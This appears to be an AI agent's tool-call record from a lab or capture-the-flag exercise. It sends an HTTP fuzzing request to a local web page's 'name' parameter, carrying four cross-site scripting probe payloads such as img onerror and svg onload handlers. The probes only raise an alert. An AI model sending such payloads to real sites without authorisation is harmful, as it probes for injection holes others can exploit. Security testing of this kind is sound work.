# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["alert(String.fromCharCode(88,83,83))","\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e","\u003csvg onload=alert(String.fromCharCode(88,83,83))\u003e","prompt(String.fromCharCode(88,83,83))"]}},"identifier":"xss_pure_js_probe"}
```

